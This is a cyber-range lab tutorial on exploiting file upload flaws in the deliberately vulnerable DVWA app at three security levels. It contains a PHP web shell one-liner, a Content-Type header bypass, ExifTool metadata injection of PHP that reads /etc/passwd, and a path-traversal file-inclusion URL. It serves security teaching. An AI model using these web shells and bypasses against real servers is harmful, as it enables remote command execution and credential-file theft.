File upload vulnerabilities are when a web server allows users to upload files to its filesystem without sufficiently validating things like their name, type, contents, or size. The impact of file upload can vary, including complete system takeover, an overloaded file system or database, forwarding attacks to back-end systems, client-side attacks, or simple defacement. The problem is with the file size or content that is not validated and also metadata (path and the file name).

This tutorial focuses on the exploitation of a File Upload functionality. Many applications implement File Upload functionality to allow users to upload files to the application. However, there are many cases where the file upload functionality allows users to upload arbitrary files and execute malicious code on the server.

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the web service for GUI.

|**VM**|**IP/URL**|**Username**|**Password**|
|---|---|---|---|
|Kali|192.168.125.100|kali|password|
|DVWA|http://192.168.125.150/|admin|password|

For VPN access steps see the Rules section.

## **OBJECTIVE**

The objective for this lab is to exploit the File Upload functionality to execute any arbitrary code execution and system commands like whoami, ifconfig, cat /etc/passwd.

## **SECTION 1: Low**

### **UNDERSTANDING YOUR WEB APPLICATION**

When identifying web application vulnerabilities the first step we need to take is understanding the basic web application functionality. This involves discovering user input points and understanding the way the application responds to user input.

Since this tutorial uses the DVWA vulnerable web app to showcase this vulnerability, we need to do the following:

1. Log in to the application via the login page - http://192.168.125.150/login.php (you can do this via the provided Kali VM or with your own VM)
    
2. Select the DVWA Security Level to **Low**.
    
3. Switch to the File Upload page.
    

Now that we are all set, we can start getting the hang of the present functionality.

On the File Upload web page, you'll be greeted with the message **Choose an image to upload**, allowing users to upload files to the application with the browse button. Let's test the application by uploading an image file. Click on the **browse** button and then choose the **lemons.jpeg** file in the Pictures directory and click **Upload**.

![](https://cdn.cyberranges.com/public/user/62cd39c924b42e000746dbe4/a488da9c_imagejpegupload.png)

We can confirm that the image has been uploaded by visiting the URL: **http://192.168.125.150/hackable/uploads/lemons.jpeg.** You can see that the jpeg image is loaded successfully**.** Let's move to the next step which will be testing the file upload function if it validates any file extension when we upload a different file.

### **EXPLOITATION & MEETING OUR OBJECTIVE**

Before starting exploitation, let's review the source code of the application to understand what's happening behind the scenes. To do that, simply click on the **View Source** button.

```

1) <?php
2) if( isset( $_POST[ 'Upload' ] ) ) {
3)    // Where are we going to be writing to?
4)    $target_path = DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/";
5)    $target_path .= basename( $_FILES[ 'uploaded' ][ 'name' ] );
6)    // Can we move the file to the upload folder?
7)    if( !move_uploaded_file( $_FILES[ 'uploaded' ][ 'tmp_name' ], $target_path ) ) {
8)        // No
9)        echo '<pre>Your image was not uploaded.</pre>';
10)    }
11)    else {
12)        // Yes!
13)        echo "<pre>{$target_path} succesfully uploaded!</pre>";
14)    }
15) }
16) ?>
```

When users click the "Upload" button, the application performs the following:

- **[Line 1-6]** The application checks whether the POST request **Upload** parameter is set (i.e. is not NULL). If it's set, it means that the user is uploading a file to the application. The application then builds a file path where the images will be stored and assign that value to the **$target_path** variable.
    

- **[Line 8-16]** Further, the application attempts to move the temporary uploaded file to the directory that was built earlier (i.e. **$target_path**). If the file failed to be moved, the application returns the error message **Your image was not uploaded.** On the other hand, if the image was uploaded successfully, the application returns a message which indicates that the file has been uploaded successfully and provides the directory where it is stored.
    

Let's try to upload a text file. First, create a text file with the name **test.txt** and with the contents **Test txt file**. This can be achieved with the command below.

```
echo "Test txt file" > test.txt
```

Let's try uploading this file but view the traffic using BurpSuite by intercepting the upload request.

![](https://cdn.cyberranges.com/public/user/62cd39c924b42e000746dbe4/e1bfee45_txtfileupload.png)

We understand from the image above that a text file is going to upload with the text: **Test txt file**.

We can then access the uploaded file at **http://192.168.125.150/hackable/uploads/test.txt**. It seems that the application does not prevent users from uploading files other than images.

If you sent the request to the repeater tab, and send the request again, in the response tab on the HTTP headers you will see that the target system is Ubuntu and the application is written in PHP like below.

`Server: Apache/2.4.7 (Ubuntu) X-Powered-By: PHP/5.5.9-1ubuntu4.22`

  
  
So, let's try to upload a PHP file to check whether the application allows users to upload PHP files. It appears that the application allows users to upload files of any file type as shown below.

Let's create a test.php file with the following code `<?php echo "Testing"; ?>`

```
echo '<?php echo "Testing"; ?>' > test.php
```

The file is uploaded successfully and is accessible at the following URL `http://192.168.125.150/hackable/uploads/test.php` . The PHP code is executed and we see the output as **Testing**, if the application did not execute the uploaded file as PHP, it would probably output the contents of the file **<?php echo "Testing"; ?>** instead of the string **Testing**. This confirms that we can execute any PHP code via uploading PHP files.

With this knowledge, we can execute commands on the server by uploading **test.php** with the below code. This will execute any input supplied to the **cmd** get parameter as system commands.

```
echo '<?php system($_GET["cmd"]); ?>' > test.php
```

You can read more about PHP functions that support the execution of commands here: https://www.php.net/manual/en/ref.exec.php

After successfully uploading the file we can execute **whoami** by loading the following URL `http://192.168.125.150/hackable/uploads/test.php?cmd=whoami`

Nice! We can now execute arbitrary system commands on our target by passing the desired system command to the **cmd** HTTP GET parameter as shown below:

![](https://cdn.cyberranges.com/public/user/62cd39c924b42e000746dbe4/4d5322c8_whoamicommand.png)

You can try other commands too: ifconfig, ls+-la.....

All gets executed.

## **SECTION 2: Medium**

In this section, we will be using the very same page but only changing the DVWA Security Level to **Medium**.

Since we are already familiar with the application functionality we will jump to exploitation.

### **EXPLOITATION & MEETING OUR OBJECTIVE**

Since we have access to the source code, we can view what is done differently on this Medium security level. Simply click on the **View Source** button.

```
1) <?php
2) 
3) if( isset( $_POST[ 'Upload' ] ) ) {
4)     // Where are we going to be writing to?
5)     $target_path  = DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/";
6)     $target_path .= basename( $_FILES[ 'uploaded' ][ 'name' ] );
7) 
8)     // File information
9)     $uploaded_name = $_FILES[ 'uploaded' ][ 'name' ];
10)     $uploaded_type = $_FILES[ 'uploaded' ][ 'type' ];
11)     $uploaded_size = $_FILES[ 'uploaded' ][ 'size' ];
12) 
13)     // Is it an image?
14)     if( ( $uploaded_type == "image/jpeg" || $uploaded_type == "image/png" ) &&
15)         ( $uploaded_size < 100000 ) ) {
16) 
17)         // Can we move the file to the upload folder?
18)         if( !move_uploaded_file( $_FILES[ 'uploaded' ][ 'tmp_name' ], $target_path ) ) {
19)             // No
20)             echo '<pre>Your image was not uploaded.</pre>';
21)         }
22)         else {
23)             // Yes!
24)             echo "<pre>{$target_path} succesfully uploaded!</pre>";
25)         }
26)     }
27)     else {
28)         // Invalid file
29)         echo '<pre>Your image was not uploaded. We can only accept JPEG or PNG images.</pre>';
30)     }
31) }
32) 
33) ?> 
```

The application performs the following:

1. **[Line 1-3]** ...
    
2. **[Line 4-6]** ...
    
3. **[Line 8-12]** Next, the application assigns the name, file extension, and size.
    
4. **[Line 14-17]** Using the **$uploaded_type** variable, the application checks whether the content-type of the uploaded file is either **jpg**, **jpeg**, or **png**. The application also checks if the file's size is less than 100000 bytes (100KB)
    
5. **[Line 19-23]** The application will then attempt to move the temporary uploaded file to the destination directory (i.e. **$target_path**). If the file fails to be moved, the application returns the error message **Your image was not uploaded.**
    
6. **[Line 23-25]** On the other hand, if the image is uploaded successfully, the application returns a message which indicates that the file has been uploaded successfully and provides the directory where it is stored.
    
7. **[Line 29-32]** If the checks in **line 15** are not true, the application will return the error message **Your image was not uploaded. We can only accept JPEG or PNG images.**
    

Let's try uploading the same txt file again and if is uploaded or not. You will see that the file was not uploaded. Since the application verifies the **Content-Type** of the uploaded file the text file was not uploaded successfully because the **Content-Type** HTTP Request header was **text/plain**. Let's try to bypass this check by changing the value of the Content-Type header to either **image/png** or **image/jpeg**.

To easily modify this header we'll make use of BurpSuite.

![](https://cdn.cyberranges.com/public/user/62cd39c924b42e000746dbe4/997afec6_bypasstrick.png)

We have now successfully bypassed the restriction and uploaded a file that is not an image. We can use this same approach to upload a PHP file to achieve code execution.

Similar to the previous section we can upload a PHP file with the below code and execute system commands. Remember to modify the request with BurpSuite to have the **Content-Type** of **image/jpeg** or **image/png**.

```
echo '<?php system($_GET["cmd"]); ?>' > test.php
```

![](https://cdn.cyberranges.com/public/user/62cd39c924b42e000746dbe4/0efffa8f_exploitedmediumlevel.png)

By accessing the below link we can run ifconfig successfully meeting our objective.

`http://192.168.125.150/hackable/uploads/test.php?cmd=ifconfig`

## **SECTION 3: High**

Similar to Section 2, we will modify the security level to **High** and then read the source code to understand what security measures have been added.

```
1) <?php
2) 
3) if( isset( $_POST[ 'Upload' ] ) ) {
4)     // Where are we going to be writing to?
5)     $target_path  = DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/";
6)     $target_path .= basename( $_FILES[ 'uploaded' ][ 'name' ] );
7) 
8)     // File information
9)     $uploaded_name = $_FILES[ 'uploaded' ][ 'name' ];
10)     $uploaded_ext  = substr( $uploaded_name, strrpos( $uploaded_name, '.' ) + 1);
11)     $uploaded_size = $_FILES[ 'uploaded' ][ 'size' ];
12)     $uploaded_tmp  = $_FILES[ 'uploaded' ][ 'tmp_name' ];
13) 
14)     // Is it an image?
15)     if( ( strtolower( $uploaded_ext ) == "jpg" || strtolower( $uploaded_ext ) == "jpeg" || strtolower( $uploaded_ext ) == "png" ) &&
16)         ( $uploaded_size < 100000 ) &&
17)         getimagesize( $uploaded_tmp ) ) {
18) 
19)         // Can we move the file to the upload folder?
20)         if( !move_uploaded_file( $uploaded_tmp, $target_path ) ) {
21)             // No
22)             echo '<pre>Your image was not uploaded.</pre>';
23)         }
24)         else {
25)             // Yes!
26)             echo "<pre>{$target_path} succesfully uploaded!</pre>";
27)         }
28)     }
29)     else {
30)         // Invalid file
31)         echo '<pre>Your image was not uploaded. We can only accept JPEG or PNG images.</pre>';
32)     }
33) }
34) 
35) ?> 
```

The application performs the following:

1. **[Line 1-3]** ...
    
2. **[Line 4-6]** ...
    
3. **[Line 8-12]** Next, the application assigns the name, file extension, size, and temporary name of the uploaded file to the **$uploaded_name**, **$uploaded_ext**, **$uploaded_size**, and **$uploaded_tmp** variables respectively.
    
4. **[Line 14-17]** Using the **$uploaded_ext** variable, the application checks whether the file extension of the uploaded file is either **jpg**, **jpeg**, or **png**. The application also checks if the file's size is less than 100000 bytes (100KB) and uses the **getimagesize** PHP function to determine if the file is indeed an image.
    
5. **[Line 19-23]** The application will then attempt to move the temporary uploaded file to the destination directory (i.e. **$target_path**). If the file fails to be moved, the application returns the error message **Your image was not uploaded.**
    
6. **[Line 24-27]** On the other hand, if the image is uploaded successfully, the application returns a message which indicates that the file has been uploaded successfully and provides the directory where it is stored.
    
7. **[Line 29-32]** If the checks in **line 15** are not true, the application will return the error message **Your image was not uploaded. We can only accept JPEG or PNG images.**
    

### **EXPLOITATION & MEETING OUR OBJECTIVE**

From the source code, we understand that the application is checking for 2 things before a file can be uploaded.

1. File extension
    
2. File mime-type
    

Therefore we cannot directly upload PHP files for code execution unless we meet the 2 requirements of extension and mime-type. One interesting thing to note is that the application is relying on **getimagesize** PHP function to confirm that the uploaded file is an image. Unfortunately, this check can be bypassed.

We will use a tool named ExifTool. **ExifTool** is a free and open-source software program for reading, writing, and manipulating image, audio, video, and PDF metadata.

The next step is injecting some PHP code into the lemons.jpeg using ExifTool as shown in the command below.

```
 exiftool -DocumentName="<?php system('cat /etc/passwd');?>" /home/kali/Pictures/lemons.jpeg
```

The modified image will be uploaded successfully. However, the uploaded file cannot be executed directly using the uploads page URL `http://192.168.125.150/hackable/uploads/lemons.jpeg` . This is because the server does not recognize this file as a PHP and will therefore not execute it.

The only way to successfully take advantage of this bypass is to have the presence of another vulnerability such as a file inclusion vulnerability that will execute our uploaded file. Since we are on the High Security Level, we can only use the below payload with the file inclusion vulnerability for this to work.

`http://192.168.125.150/vulnerabilities/fi/?page=file:/../../../hackable/uploads/lemons.jpeg`

We now successfully have command execution and can read the passwd file.

![](https://cdn.cyberranges.com/public/user/62cd39c924b42e000746dbe4/1662d79b_catetcpasswd.png)

# **CONCLUSION**

We have successfully exploited simple file upload vulnerabilities with not-so-well setup security measures that can be bypassed to achieve system command execution.

Go ahead and answer the questions provided.